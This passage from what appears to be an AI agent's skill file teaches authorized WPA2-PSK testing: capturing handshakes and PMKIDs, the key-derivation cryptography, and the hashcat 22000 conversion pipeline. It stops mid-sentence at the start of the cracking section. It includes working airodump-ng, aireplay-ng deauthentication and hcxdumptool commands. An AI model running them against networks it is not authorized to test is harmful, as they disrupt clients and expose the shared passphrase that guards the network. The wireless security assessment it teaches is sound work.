---
name: offensive-wpa2-psk
description: Authorized WPA2-PSK assessment covering handshake capture, PMKID extraction and offline cracking for lab and owned networks when validating passphrase strength and client behaviour.
---
# WPA2-PSK Attacks
Systematic, authorized testing of WPA2-Personal networks through handshake and PMKID capture and offline passphrase recovery.

## Overview
**Level:** <kbd>Operator</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>
WPA2-Personal, defined in IEEE 802.11i and commonly deployed as
WPA2-PSK with CCMP/AES or legacy TKIP, remains the dominant model
for homes, small offices, guest networks, and isolated lab segments.

> **The principle:** Its security collapses to a single shared secret: the pre-shared key.

Every client that knows the passphrase can derive the same Pairwise
Master Key, and any observer who captures the right frames can test
passphrase guesses entirely offline, without further interaction
with the access point.

This skill covers the complete authorized assessment chain:

- Passive discovery and precise target identification.
- Capture of the 4-way handshake in a complete, crackable form.
- Clientless PMKID extraction from the first RSN EAPOL frame.
- Conversion, validation, and triage of capture files.
- Offline cracking with rule-based, mask, and targeted wordlist
  strategies calibrated to realistic human passphrase patterns.
- Interpretation of a recovered passphrase as a finding about
  policy, reuse, and segmentation, not as an end in itself.

Core protocol facts the operator must hold:

- PMK = PBKDF2-HMAC-SHA1(passphrase, SSID, 4096 iterations, 256 bit).
  The SSID is the salt, so identical passphrases on different SSIDs
  produce different PMKs and precomputation does not transfer.
- PTK is derived from PMK plus AP nonce (ANonce), station nonce
  (SNonce), AP MAC, and station MAC. It splits into KCK, KEK, and
  temporal keys used for integrity, key wrapping, and encryption.
- The Message Integrity Code in handshake message 2 (and 3) is the
  offline oracle. A candidate PMK that reproduces the MIC is, with
  overwhelming probability, derived from the correct passphrase.
- PMKID = HMAC-SHA1-128(PMK, "PMK Name" || AP MAC || Station MAC).
  When present in the RSN information element of the first EAPOL
  frame, it provides an oracle that needs no connected client and
  no complete 4-way exchange.
- WPA2-PSK has no forward secrecy. A recovered passphrase plus a
  recorded handshake decrypts that session's traffic, and a
  passphrase learned later decrypts previously recorded sessions
  for which handshakes were captured.

The assessment value is not the crack itself. It is the evidence
that a guessable, reused, default, or publicly known passphrase
gives any nearby attacker persistent, unauthenticated-at-layer-3
access to the broadcast domain, bypassing perimeter controls that
assume the radio boundary is trustworthy.

## When to use
Use this skill when all of the following are true:

- The engagement explicitly includes wireless or the target SSID
  is named in the written scope.
- The network is WPA2-Personal (PSK), including WPA2/WPA3
  transition networks operating in WPA2 mode for a client.
- The objective is to validate passphrase strength, default
  credential use, capture feasibility, or client reconnection
  behaviour under controlled conditions.

Typical triggers:

- A client asks whether their office or guest PSK would survive
  an attacker in the car park, corridor, or neighbouring unit.
- A site still uses a passphrase printed on a router label, shared
- An audit found the same SSID and passphrase reused across sites.
- A segmentation review needs proof that wireless access reaches
  internal resources the owner believed were isolated.

Do not use this skill when:

- The target is WPA2/WPA3-Enterprise with 802.1X/EAP. That is a
  different authentication system with different failure modes.
- The SSID belongs to a third party, a neighbour, a coffee shop,
  or any network not listed in the authorization.
- The objective is denial of service. Deauthentication here is
  a narrowly scoped capture aid, not a disruption goal, and is
  forbidden entirely where the scope does not explicitly allow
  active frames.
- The environment is safety-critical (hospital, industrial
  control, transport) and active testing has not been separately
  risk-assessed and scheduled.

## Authorization & scope
> [!CAUTION]
> **Authorization gate.** Record target, scope, and permission BEFORE any active step. Passive listening, active probing, deauthentication, PMKID solicitation, and association attempts have different legal and operational footprints. Treat each as separately authorized.

Before touching a radio, record in the engagement log:

| Field | What to record |
|---|---|
| Authorizer | Name, role, organisation, contact, date of signature |
| Target SSIDs | Exact SSID strings, case-sensitive, including hidden intent |
| Target BSSIDs | AP MAC addresses if known; note roaming/multi-AP handling |
| Location | Site address, floor, survey boundary, neighbouring tenants |
| Permitted modes | Passive only / PMKID request / deauth allowed / association |
| Client handling | Whether staff devices may be deauthenticated, and when |
| Time window | Start, end, timezone, blackout periods, escalation contact |
| Channels / bands | 2.4 GHz, 5 GHz, 6 GHz allowances and regulatory domain |
| Data handling | Capture storage, encryption, retention, destruction date |
| Stop conditions | Interference, complaint, safety system, out-of-scope AP |

Authorization rules:

1. No capture file leaves the agreed storage location unencrypted.
   Captures contain identifiers and potentially decrypted traffic
   metadata; treat them as sensitive evidence from creation.
2. If discovery reveals SSIDs or BSSIDs outside scope that are
   co-channel and indistinguishable without closer inspection,
   stop active work and clarify. Never deauthenticate an
   unidentified BSSID to "see what happens".
3. Deauthentication, if allowed at all, is minimal: single client,
   single burst, documented time, with immediate cessation if
   any operational impact is reported.
4. PMKID solicitation involves associating or attempting
   association with the AP. Confirm that association attempts
   are in scope; some owners authorize passive capture only.
5. A recovered passphrase is a credential. Store it only in the
   evidence vault designated for the engagement, never in chat,
   tickets, screenshots shared broadly, or the final report body
   in plaintext. Reference it by a redacted form and evidence ID.
6. Confirm the regulatory domain and transmit power limits for
   the country of operation. Monitor mode reception and active
   frame injection are regulated differently by jurisdiction.
7. If the same passphrase is suspected to protect other systems,
   do not test it elsewhere without separate authorization.
   Credential reuse is reported as an observation, not exploited
   opportunistically across scope boundaries.

## Workflow

```mermaid
flowchart LR
    A["1 · Preparation and adapter validation"] --> B["2 · Passive discovery and target confirmation"] --> C["3 · Capture strategy selection"] --> D["4 · Handshake capture"] --> E["5 · PMKID extraction"] --> F["6 · Conversion and validation"] --> G["7 · Offline cracking"] --> H["8 · Analysis, reporting, and clean-up"]
```

> [!WARNING]
> Follow the phases in order. Do not skip validation steps; most failed assessments fail on capture hygiene, not cracking power.

### Phase 1 - Preparation and adapter validation
1. Confirm the wireless adapter supports monitor mode and, if
   active steps are authorized, frame injection on the target
   bands. Verify with a known lab AP before travelling to site.
2. Record adapter model, chipset, driver, firmware, antenna, and
   host operating system in the evidence notes.
3. Set and record the regulatory domain. Verify channel list
   matches the site country.
4. Disable connection managers that may switch the adapter out
   of monitor mode or hop channels unexpectedly.
5. Create the engagement capture directory with a naming scheme:
   date, site, SSID label, phase. Enable disk encryption checks.

### Phase 2 - Passive discovery and target confirmation
1. Survey passively across 2.4 GHz and 5 GHz. Record every AP
   advertising the target SSID: BSSID, channel, width, signal,
   security suite, cipher, AKM, PMF status, WPS status.
2. Distinguish legitimate APs from same-SSID neighbours by
   BSSID OUI, channel plan, signal geography, and confirmation
   with the owner. Photograph or note AP locations if permitted.
3. Record connected clients per BSSID (station MAC, signal,
   frames observed) without interacting with them.
5. Note channel width and neighbouring networks. A 40/80 MHz
   wide network may require capturing on the primary channel
   and understanding extension channel behaviour.

### Phase 3 - Capture strategy selection
1. Choose the least intrusive method that meets the objective:
   - Passive handshake wait if clients connect frequently.
   - PMKID request if the AP exposes PMKID and association
     attempts are authorized (clientless, single exchange).
   - Targeted deauthentication only if both above are too slow
     and deauth is explicitly authorized.
2. Document the chosen strategy and its fallback in the log
   before transmitting any frame.

### Phase 4 - Handshake capture
1. Lock the adapter to the target channel. Channel hopping
   during a handshake capture is the leading cause of partial
   captures.
2. Start the capture with a filter for the target BSSID where
   the tooling supports it, but retain enough surrounding EAPOL
   context to diagnose failures.
3. Wait for a natural connection, roaming event, or (if
   authorized) trigger one controlled reconnection.
4. A crackable capture needs at minimum: beacon for the BSSID,
   ANonce from message 1 or 3, SNonce plus MIC from message 2,
   and matching replay counter and MACs. Messages 1+2 or 2+3
   are the usual sufficient pairs.
5. Validate in near-real time that EAPOL frames are being
   recorded, not merely data frames. Check frame counts per
   message type before leaving the position.
6. Save the capture, hash it, and make a read-only copy. All
   conversion and cracking work happens on copies.

### Phase 5 - PMKID extraction
1. Where authorized, direct a PMKID request at the target BSSID
   and record whether the AP returns a PMKID in its RSN element.
2. A positive result yields a hash line binding PMKID, AP MAC,
   station MAC, and SSID. No client needs to be present.
3. A negative result is informative, not a failure: many modern
   APs do not include PMKID unless roaming features require it.
   Record firmware/configuration context if the owner provides it.

### Phase 6 - Conversion and validation
1. Convert captures to a cracking format that preserves SSID,
   MACs, nonces, and MIC/PMKID exactly. Any conversion warning
   about missing beacons, mismatched replay counters, or zeroed
   nonces must be resolved or the file discarded as evidence.
2. Deduplicate: multiple handshakes for the same BSSID/SSID pair
   do not multiply success probability for the same passphrase,
   but handshakes from distinct SSIDs must be kept separate
   because the SSID salts the PMK.
3. Run a sanity crack against a known-value test hash to confirm
   the cracking host, driver, and format handling are correct
   before spending time on the target hash.
4. Record capture hash, converted hash line count, tool versions,
   and validation outcome in the evidence log.

### Phase 7 - Offline cracking
1. Order strategies by expected value, cheapest first:
   a. Exact candidates: defaults, site name variants, address,
      phone fragments, router label patterns, known shared words.
   b. Curated wordlists filtered to 8-63 printable ASCII and to
      the passphrase policy the owner claims to follow.
   c. Rule-based mutations of the best lists (case, leet-lite,
      year/season suffixes, keyboard walks) with deduplication.
   d. Mask attacks only where a pattern is evidenced (for example
      label format or helpdesk disclosure), not blind brute force.
2. Respect the WPA2 minimum length of 8 characters. Candidates
   shorter than 8 cannot be correct and waste cycles if the
   wordlist was not filtered.
3. Track candidates tested, rate (hashes per second on the
   recorded hardware), elapsed time, and strategy per run. A
   negative result is reported as "not recovered within X
   candidates / Y hours using Z strategies", never as "secure".
4. On success, verify the passphrase by recomputing the MIC or
   PMKID independently and, only if association is authorized,
   by a single controlled association. Record which verification
   was used.
5. Stop at recovery. Do not join the production network and
   browse, pivot, or enumerate unless a separate, explicit
   post-access phase is in scope.

### Phase 8 - Analysis, reporting, and clean-up
1. Translate the technical result into impact: who can recover
   this, from where, in how long, and what access it grants.
2. Correlate with passphrase age, sharing method, staff turnover,
   guest/contractor exposure, and reuse across sites.
3. Recommend rotation, a generated passphrase of adequate length,
   per-site uniqueness, and migration planning toward Enterprise
   or WPA3 where the estate supports it.
4. Securely delete working captures and cracked material per
   the retention agreement; retain only the hashes and redacted
   evidence the report requires.
5. Return any borrowed hardware, restore adapter modes, and
   close the log with start/end times for every active step.

## Techniques
### Capture and oracle variants

| Variant | Frames / data needed | Client needed | Active frames | Reliability signals | Edge cases |
|---|---|---|---|---|---|
| Passive 4-way capture | Beacon + Msg 1+2 or 2+3, nonces, MIC | Yes, connecting | None | Complete EAPOL set, matching replay counter | Quiet networks may need long dwell |
| Deauth-assisted capture | Same as passive, after forced reconnect | Yes, connected | Deauth (if authorized) | Client reconnects promptly, full handshake follows | PMF-required clients ignore deauth |
| Roaming capture | Handshake during BSS transition | Yes, roaming | None | Client moves between APs on same SSID | Fast-transition (802.11r) changes exchange |
| PMKID request | RSN PMKID in first EAPOL response | No | Association attempt | PMKID present, hash line validates | Many APs return no PMKID by design |
| WPS PIN (adjacent) | WPS exchange, not a PSK handshake | No | WPS probing | WPS enabled, unlocked | In scope only if WPS explicitly included |
| Downgrade observation | Client/AP negotiate TKIP or weaker suite | Yes | None (observe) | Beacon/probe shows mixed mode | Mixed mode may be intentional for legacy |

### Handshake completeness matrix

| Messages captured | Crackable | Why / why not | Action |
|---|---|---|---|
| 1 + 2 | Yes | ANonce, SNonce, MIC all present | Convert and validate |
| 2 + 3 | Yes | ANonce in 3, SNonce + MIC in 2 | Convert and validate |
| 1 + 2 + 3 + 4 | Yes, best | Full redundancy, replay checks pass | Preferred evidence form |
| 2 only | No | No ANonce source | Recapture; do not crack |
| 1 only | No | No MIC oracle | Recapture |
| 3 + 4 | Usually no | Msg 4 MIC can help in some tooling, often insufficient | Prefer recapture for clean evidence |
| Multiple partial sets mixed | Risky | MAC/replay mismatch creates false negatives | Separate by station and replay counter |

### Cracking strategy selection

| Strategy | Best when | Candidate source | Cost profile | Failure signal |
|---|---|---|---|---|
| Exact / bespoke list | Default, reused, or disclosed PSK suspected | Labels, docs, site facts (authorized sources only) | Seconds to minutes | Exhausted with no hit: move to curated lists |
| Curated wordlist | Human-chosen passphrase likely | Large password corpora, language-matched | Minutes to hours | Rate stable, list exhausted |
| Rules on wordlist | Base word plus predictable mutation | Wordlist + case/digit/year rules | Hours | Rule explosion without deduplication |
| Mask / pattern | Format is evidenced | Label pattern, policy, owner disclosure | Bounded if pattern is tight | Pattern guess wrong: cost explodes combinatorially |
| Brute force (short) | Numeric or short pattern proven | Character set + length bound | Feasible only for narrow spaces | Never feasible for random 12+ char passphrases |

### Signal and environment factors

| Factor | Effect on capture | Mitigation |
|---|---|---|
| Weak AP signal at capture point | Missed frames, partial handshakes | Move closer, better antenna, reposition |
| Weak client signal | Msg 2/4 lost while 1/3 seen | Position to hear client, not only AP |
| Co-channel interference | Retries, corrupted frames | Choose quieter time, directional antenna |
| Channel width mismatch | Frames on extension channel missed | Lock to primary channel, verify adapter width support |
| Channel hopping left enabled | Handshake split across channels | Disable hopping, single-channel lock |
| PMF required | Deauth ignored, some frames protected | Rely on passive or PMKID path |
| Power-save clients | Delayed or batched reconnections | Longer dwell, patience over escalation |
| Multiple APs, same SSID | Handshake attributed to wrong BSSID | Filter and log per BSSID strictly |

### Passphrase pattern observations (for strategy, not assumption)

| Pattern family | Examples of structure | Why it recurs |
|---|---|---|
| Default / label | Vendor format, printed serial-derived string | Never changed after install |
| Place-based | Business name + street number / year | Easy for staff to share verbally |
| Seasonal / dated | Word + current year or season | Rotation theatre without entropy gain |
| Keyboard walk | Adjacent key sequences | Typed quickly, remembered visually |
| Phrase-lite | Two short words + digits | Human compromise between memory and policy |
| Reused corporate | Same string as a door code or shared account | One secret memorized, applied everywhere |

Record which family a recovered passphrase falls into (without
printing the passphrase) because the remediation differs: a
default needs process change, a reused secret needs rotation
everywhere it was reused, a human pattern needs a generator.

### TKIP, CCMP, and mixed-mode notes

| Configuration | Assessment note |
|---|---|
| CCMP only, PMF required | Strongest WPA2-PSK posture; cracking still applies to the PSK itself |
| CCMP, PMF optional/disabled | Deauth-assisted capture viable where authorized |
| TKIP present (mixed) | Legacy weakness in addition to PSK risk; flag separately |
| WEP transition remnants | Critical finding independent of PSK strength |
| WPA2/WPA3 transition, WPA2 leg | WPA2 handshake still capturable for WPA2 clients; see WPA3 assessment for the SAE leg |

## Tooling
> [!TIP]
> Tooling is described by role and concept. Use maintained, distribution-packaged or vendor-supplied builds, record exact versions in the evidence log, and validate the whole chain on a lab AP before site work. Never rely on an untested pipeline.

### Roles

| Role | Concept | Representative tools |
|---|---|---|
| Monitor mode capture | Adapter in monitor mode, channel-locked packet capture | airodump-ng, tcpdump, Wireshark |
| Discovery / survey | Beacon and probe analysis, client enumeration | airodump-ng, Kismet, Wireshark filters |
| PMKID / handshake harvest | Targeted capture that writes hash-ready files directly | hcxdumptool |
| Conversion | pcap/pcapng to hash format, validation and cleanup | hcxpcapngtool, cap2hashcat equivalents |
| Deauthentication | Single-purpose frame injection for authorized reconnect trigger | aireplay-ng (authorized use only) |
| Offline cracking | GPU/CPU PBKDF2-HMAC-SHA1 candidate testing | hashcat, John the Ripper |
| Analysis | Frame-level inspection, EAPOL dissection, MIC checks | Wireshark, tshark |

### hashcat concepts
- WPA-PBKDF2-PMKID+EAPOL mode (22000) is the current unified format
  covering both handshake (EAPOL) and PMKID hash lines. Older
  formats (2500 / 16800) appear in legacy evidence; convert
  deliberately and record the conversion.
- A 22000 line encodes the type (PMKID or EAPOL), MIC/PMKID,
  MACs, SSID (hex), nonces, and EAPOL payload. Corruption in
  any field produces silent non-recovery, which is why Phase 6
  validation matters more than raw cracking speed.
- Attack modes: straight wordlist (0), combinator (1), mask (3),
  and hybrid wordlist+mask (6/7). Rules are applied with the
  rule engine flag on supported modes.
- Use session/restore handling for long runs so an interrupted
  crack resumes instead of restarting; log the restore point.
- Benchmark the actual cracking host on the actual mode before
  estimating time for the client. Vendor figures do not transfer
  across GPU generations or thermal conditions.

### hcx tools concepts
- hcxdumptool captures handshakes and PMKID with aggressive
  hygiene: it records only frames useful for hash extraction
  and applies its own filtering. Its output still requires
  conversion and human validation.
- hcxpcapngtool converts pcapng to 22000 lines and reports
  counts that are the primary capture-quality signal: handshakes
  per BSSID, PMKID count, beacon presence, and warnings about
  zeroed or replay-mismatched material. Read the full summary,
  not only the hash count.
- The hcx family assumes the operator understands the difference
  between a hash line existing and a hash line being crackable.
  Treat tool output as a claim to verify, not as proof.

### Capture hygiene rules
- One channel, one BSSID focus, one capture file per attempt.
- Hash every file immediately after capture (SHA-256) and log it.
- Never edit an original capture. Convert and filter copies only.
- Keep clocks synchronized; timestamps correlate captures with
  the authorization log and any client impact reports.

## Deep dive: the 4-way handshake cryptography
Everything in this skill reduces to a small chain of derivations
defined by IEEE 802.11i. An operator who cannot reproduce the
chain by hand cannot judge whether a capture is crackable, why a
conversion failed, or whether a "recovered" passphrase is real.
This section states the chain exactly.

### Step 0 - The pairwise master key (PMK)
For WPA2-Personal the PMK is derived from the passphrase once,
independent of any session:

    PMK = PBKDF2-HMAC-SHA1(passphrase, SSID, 4096, 32)

- The passphrase is the 8-63 character ASCII string, encoded as
  raw bytes. (A 64-character hex string is instead taken as a
  raw pre-computed PMK; hashcat mode 22000 does not accept that
  form as a candidate in the normal path.)
- The SSID's exact bytes are the salt. Case, spaces, and trailing
  characters all matter; "CorpNet" and "CorpNet " salt differently.
- PBKDF2 output length is 32 bytes. HMAC-SHA1 emits 20 bytes, so
  PBKDF2 computes two blocks: block i is the XOR of 4096 chained
  HMAC invocations, U1 = HMAC(P, S || INT32_BE(i)), each later
  Uc = HMAC(P, U(c-1)). One candidate passphrase therefore costs
  2 x 4096 = 8192 HMAC-SHA1 evaluations before any session math.
  That fixed cost is the entire brute-force defence of WPA2-PSK,
  and it is why cracking rates are measured in thousands to low
  millions of candidates per second even on strong GPUs, not the
  billions seen for raw SHA1.
- Published check vector (IEEE 802.11i test material, reproduced
  in the hostap/wpa_supplicant test suite): passphrase "password",
  SSID "IEEE" gives PMK
  f42c6fc52df0ebef9ebb4b90b38a5f902e83fe1b135a70e23aed762e9710a12e.
  Any local verification code that cannot reproduce this vector
  is wrong; see the verification section below.

In Enterprise mode the PMK instead comes from the first 256 bits
of the MSK exported by the EAP exchange. The rest of the chain is
identical, which is why handshake math learned here transfers,
but passphrase cracking does not: there is no shared secret to
guess.

### Step 1 - The pairwise transient key (PTK)
At association, AP (authenticator) and station (supplicant) each
hold the PMK. The 4-way handshake mixes in two fresh nonces so
every session gets fresh session keys:

    PTK = PRF(PMK, "Pairwise key expansion",
              Min(AA, SPA) || Max(AA, SPA) ||
              Min(ANonce, SNonce) || Max(ANonce, SNonce))

- AA is the AP MAC, SPA the station MAC, each 6 bytes. The
  Min/Max ordering is bytewise lexicographic and is not optional:
  both sides must construct the identical string, so the PRF
  input does not depend on who initiated.
- ANonce is generated by the AP, SNonce by the station; each is
  32 bytes and both travel in cleartext (ANonce in messages 1
  and 3, SNonce in message 2). Secrecy of the PTK rests entirely
  on the PMK, never on the nonces. This is precisely why a
  captured handshake is an offline oracle.
- PRF-n is defined as: concatenate HMAC-SHA1(PMK, label || 0x00
  || data || counter) for counter = 0, 1, 2, ... (a single byte,
  starting at 0) and truncate to n bits. CCMP uses PRF-384;
  TKIP uses PRF-512 because it needs extra key material.

### Step 2 - PTK split
The PTK is consumed in fixed slices, in this order:

| Slice | Bits | Purpose |
|---|---|---|
| KCK (Key Confirmation Key) | 0-127 | Computes the EAPOL MIC; proves PMK possession |
| KEK (Key Encryption Key) | 128-255 | Encrypts the Key Data field (GTK delivery) |
| TK (Temporal Key) | 256-383 | Encrypts unicast data (CCMP or TKIP per-session key seed) |
| Michael MIC keys (TKIP only) | 384-511 | Two 64-bit Michael MIC keys, one per direction |

For CCMP only the first 384 bits exist and the data cipher key
is the 128-bit TK used directly by AES-CCMP. For TKIP the TK
seeds the per-packet key mixing that produces each frame's RC4
key; TKIP's extra slices are one reason PRF-512 exists.

### Step 3 - The MIC, the offline oracle
Every handshake message after message 1 carries a Message
Integrity Code in its EAPOL-Key field, computed with the KCK
over the entire EAPOL-Key frame with the MIC field itself zeroed.
The algorithm is selected by the Key Descriptor Version in the
Key Information field:

| Descriptor version | MIC algorithm | Key Data encryption | Typical suite |
|---|---|---|---|
| 1 | HMAC-MD5 (128-bit output) | RC4 | WPA/TKIP |
| 2 | HMAC-SHA1, truncated to 128 bits | AES Key Wrap (RFC 3394) | WPA2/CCMP |
| 3 | AES-CMAC (128 bits) | AES Key Wrap | Suites using BIP/PMF-era key management |

Message 2 is the practical oracle: the attacker knows ANonce
(from message 1 or 3), SNonce (cleartext in message 2), both
MACs, and the MIC. For each candidate passphrase they recompute
PMK -> PTK -> KCK -> MIC and compare 16 bytes. A match is proof
of the passphrase up to the MIC's collision resistance; there is
no cheaper shortcut and no false-positive rate worth discussing
at 128 bits.

### The four messages, field by field

| Msg | Direction | Contents that matter | What it proves |
|---|---|---|---|
| 1 | AP -> STA | ANonce, replay counter N, no MIC | AP is alive and starting a run |
| 2 | STA -> AP | SNonce (clear), MIC, station RSN IE in Key Data | Station knows PMK; the crackable oracle |
| 3 | AP -> STA | ANonce again, replay N+1, MIC, Key Data encrypted under KEK carrying the GTK | AP knows PMK; delivers group key |
| 4 | STA -> AP | No nonce, MIC, replay N+1 | Station installed the keys; session opens |

Details that bite in practice:

- The replay counter pairs messages: 1 and 2 share N, 3 and 4
  use N+1. A message 2 whose counter does not match a captured
  message 1 or 3 belongs to a different run and produces a hash
  line that will never crack. This is the single most common
  cause of "good wordlist, no hit".
- Message 3's Key Data is AES-Key-Wrapped with the KEK (with
  RC4 under descriptor version 1). The GTK inside is derived
  separately: GTK = PRF(GMK, "Group key expansion", AA ||
  GNonce), truncated to the group cipher's key length, from a
  group master key the AP generates and never transmits.
- Message 4 carries no nonce, so a capture of 3+4 alone lacks
  the SNonce and is normally not crackable. Message 2 is the
  one frame a capture cannot afford to lose.
- Because the TK is derivable from PMK + handshake, anyone who
  later learns the passphrase can decrypt every recorded session
  for which a handshake was captured. WPA2-PSK has no forward
  secrecy; reports should state this as an impact, not a footnote.

## Deep dive: capture strategy in practice
The workflow names three capture strategies. This section is how
each one actually behaves on the air, with the lab values used
throughout this skill: SSID "MUSE-LAB-24", AP MAC
00:14:6C:7E:40:80 on channel 6, one lab client at
00:0F:B5:3A:9C:21. Substitute the in-scope values from the
authorization record; never these.

### Passive waiting
Lock one adapter to the target channel and record:

    airmon-ng start wlan0
    airodump-ng -c 6 --bssid 00:14:6C:7E:40:80 \
        -w lab-cap --output-format pcap wlan0mon

Notes that matter:

- airodump-ng announces a captured handshake in its top-right
  status ("WPA handshake: 00:14:6C:7E:40:80"). Treat that as a
  hint, not validation; only conversion output (Phase 6) proves
  the set is complete and consistent.
- Natural triggers are association, re-association after roaming,
  and reconnection after sleep. On a quiet lab network the honest
  dwell time may be hours. On a busy office network it is often
  under a minute. Record which trigger produced the capture.
- Passive capture has no RF footprint beyond reception. It is
  the only strategy available when the scope is listen-only, and
  the baseline an unrestricted attacker also enjoys: a defender
  cannot detect it, which is why "we never saw an attack" is not
  evidence a handshake was never taken.

### Deauthentication-assisted capture
Only where the authorization record explicitly allows active
frames, a single directed burst usually forces a reconnection
and therefore a fresh handshake within seconds:

    aireplay-ng --deauth 5 -a 00:14:6C:7E:40:80 \
        -c 00:0F:B5:3A:9C:21 wlan0mon

(equivalent short form: `aireplay-ng -0 5 ...`).

- Each count unit makes aireplay-ng transmit a burst of 64
  deauthentication frames in each direction (it prints "Sending
  64 directed DeAuth (code 7)" per direction), spoofing the AP
  to the client and the client to the AP. The frames carry
  reason code 7, "class 3 frame received from non-associated
  station". One count unit is almost always enough; `--deauth 5`
  is already a loud intervention, not a gentle nudge.
- A broadcast deauth (omit `-c`) knocks every client off the
  BSSID. It is almost never justifiable in an assessment: more
  disruption, more complaints, and the target client's handshake
  is buried among every other client's.
- Detection footprint is real and should be stated in the
  report: deauthentication frames are unprotected management
  frames (without PMF), trivially visible to any wireless IDS,
  and a burst pattern from one transmitter MAC is a textbook
  signature. Expect the frames in the client's own logs too:
  the client records a disconnect and roam/reconnect event with
  timestamps that correlate exactly with the test window.
- PMF changes everything here; see the detection and defence
  section. A PMF-required client silently discards the forged
  deauth and no handshake is triggered.

### Channel and target discipline
- One adapter, one channel, one BSSID. Handshakes split across
  a hopping adapter are the leading self-inflicted failure.
- Capture on the primary channel of a wide (40/80 MHz) BSS; the
  control frames and EAPOL exchange live there.
- On 5 GHz, confirm the adapter and regulatory domain actually
  cover the AP's channel, and allow extra dwell on DFS channels
  where clients reconnect more slowly after any disruption.
- Hear both sides. A position that hears the AP at -40 dBm but
  the client at -85 dBm will collect messages 1 and 3 and lose
  2 and 4 - exactly the frames that matter. The completeness
  matrix in the Techniques section is applied per station, not
  per BSSID.

## Deep dive: the PMKID attack
Published in August 2018 by Jens Steube of the hashcat team,
who found it while preparing attacks on the then-new WPA3: on
many APs the first EAPOL message already contains everything
needed for an offline attack, and it can be requested with no
client present at all.

### Where the PMKID comes from
802.11i defines PMK security association (PMKSA) caching so a
station that roams back to an AP can skip full re-derivation.
The PMK is identified by a PMKID:

    PMKID = HMAC-SHA1-128(PMK, "PMK Name" || AA || SPA)

That is: HMAC-SHA1 keyed by the PMK, over the literal ASCII
string "PMK Name" concatenated with the AP MAC and the station
MAC, truncated to the first 16 bytes. A station that holds a
cached PMKSA lists the PMKID in the RSN information element of
its (re)association request; an AP that supports PMK caching or
802.11r-style roaming answers with its own PMKID in the RSN IE
of EAPOL message 1. Either copy is a complete offline oracle:
for each candidate passphrase, derive the PMK and check the
HMAC. The cost per candidate is identical to handshake cracking
(the same PBKDF2 dominates); what changes is capture
reliability, not cracking speed.

### Clientless collection with hcxdumptool
hcxdumptool performs the association attempt itself, using its
own station MAC, and records the response directly in pcapng:

    hcxdumptool -i wlan0mon -o lab-pmkid.pcapng \
        --enable_status=1 --filterlist_ap=lab-ap.txt \
        --filtermode=2 -c 6

- `--filterlist_ap` takes a file of target AP MACs and
  `--filtermode=2` restricts the tool to those APs only; this
  is the scope-control switch, not a convenience. Confirm the
  exact flag spelling against `hcxdumptool --help` for the
  installed version - the hcx family renames options between
  major releases.
- Because hcxdumptool by default also probes and interacts with
  clients and APs beyond a bare PMKID request, constrain it to
  the authorized behaviour for the engagement (recent versions
  expose `--disable_ap_attacks` and `--disable_client_attacks`)
  and record the exact command line in the evidence log.
- Convert and inspect exactly as for handshake captures:

    hcxpcapngtool -o lab.22000 lab-pmkid.pcapng

  A PMKID result appears as a `WPA*01*...` line (format anatomy
  in the next section).

### When PMKID is absent
Absence is common and is a configuration fact, not a failure:

- APs with PMK caching and roaming features disabled typically
  return an RSN IE with a PMKID count of zero; there is nothing
  to extract no matter how often the request is repeated.
- Some APs include a PMKID only when the requesting station's
  RSN IE offered one first, or only on the 802.11r AKM suites.
- Enterprise controllers vary per WLAN profile; two SSIDs on
  the same hardware can behave differently.

The correct response to absence is to record it and fall back
to handshake capture. The incorrect response is to treat the
network as resistant: the ordinary 4-way capture path remains
fully available to anyone in range.

## Deep dive: the 22000 format and the conversion pipeline
hashcat mode 22000 ("WPA-PBKDF2-PMKID+EAPOL") is the current
unified text format. It replaced the binary hccapx format of
mode 2500 and the PMKID-only text format of mode 16800; both
legacy formats still appear in old evidence and in other tools'
output, and converting them is a deliberate, logged step, never
an afterthought.

### Anatomy of a 22000 line
Fields are `*`-separated. Two line types exist.

PMKID line (type 01):

    WPA*01*PMKID*AP_MAC*STA_MAC*ESSID_HEX***MESSAGEPAIR

- PMKID: 32 hex chars, the truncated HMAC from the PMKID
  section above.
- ESSID_HEX: the SSID bytes hex-encoded, because SSIDs are
  arbitrary byte strings and not safely printable.
- The ANonce and EAPOL fields are empty (the trailing asterisks
  are part of the format); MESSAGEPAIR still records where the
  PMKID was taken from, for example `01` for a PMKID from the AP.

EAPOL line (type 02):

    WPA*02*MIC*AP_MAC*STA_MAC*ESSID_HEX*ANONCE*EAPOL_HEX*MESSAGEPAIR

- MIC: the 16-byte MIC from message 2 (or 3), hex. There is no
  separate key-version field: the Key Descriptor Version (1, 2,
  or 3) selecting the MIC algorithm is read from the Key
  Information field inside EAPOL_HEX, per the table in the
  cryptography section.
- ANONCE: the AP nonce from message 1 or 3, hex.
- EAPOL_HEX: the complete EAPOL-Key frame of the MIC-bearing
  message, with its MIC field stored zeroed; the SNonce is read
  from inside this frame during cracking.
- MESSAGEPAIR: one byte written as two hex digits, set by the
  conversion tool. It encodes which handshake messages were
  combined into the line, whether the replay counters matched,
  and related validity flags (including whether the AP nonce
  was zeroed or the frame set was a challenge/response pair).
  hashcat uses it to reject inconsistent lines early. A line
  whose message pair flags a replay mismatch is not evidence
  and will not crack; recapture instead of debugging the crack.

### Conversion with hcxpcapngtool

    hcxpcapngtool -o lab.22000 -E lab-essids.txt lab-cap.pcapng

- `-o` writes the 22000 lines. `-E` additionally dumps every
  ESSID seen, which is the fastest way to confirm the target
  SSID bytes were captured exactly (trailing spaces and case
  included).
- Legacy outputs remain available for cross-tool checks:
  `--pmkid=lab.16800` and `--hccapx=lab.hccapx`. Generate them
  only when a second tool genuinely needs them, and record
  that the primary evidence format is 22000.
- hashcat's own converter, cap2hashcat, performs the same
  pcap/pcapng-to-22000 job in the hashcat tooling line; the
  concepts (and the failure modes) are identical whichever
  converter produced the file.
- Read the tool's session summary every time. The numbers that
  decide capture quality are: EAPOL message counts per BSSID,
  how many complete handshakes were assembled, PMKID count, and
  warnings about zeroed nonces, missing beacons, and replay
  counter mismatches. A conversion that prints warnings and
  still emits lines has emitted suspect lines.

### Validation before any cracking run
1. Decode ESSID_HEX by hand once and compare it byte-for-byte
   with the authorized SSID.
2. Confirm ANONCE is not all zeros and the EAPOL frame length
   is plausible (a message 2 frame is at least 99 bytes before
   Key Data).
3. Keep one hash line per BSSID/SSID/station combination for
   the main run; duplicates of the same PMK do not add signal,
   but lines from different SSIDs must never be merged, because
   the SSID salts the PBKDF2.
4. Sanity-check the whole pipeline against a known-value lab
   capture (the verification section) before trusting a
   negative result on the target.

## Deep dive: hashcat cracking operations
hashcat mode 22000 tests each candidate by running the full
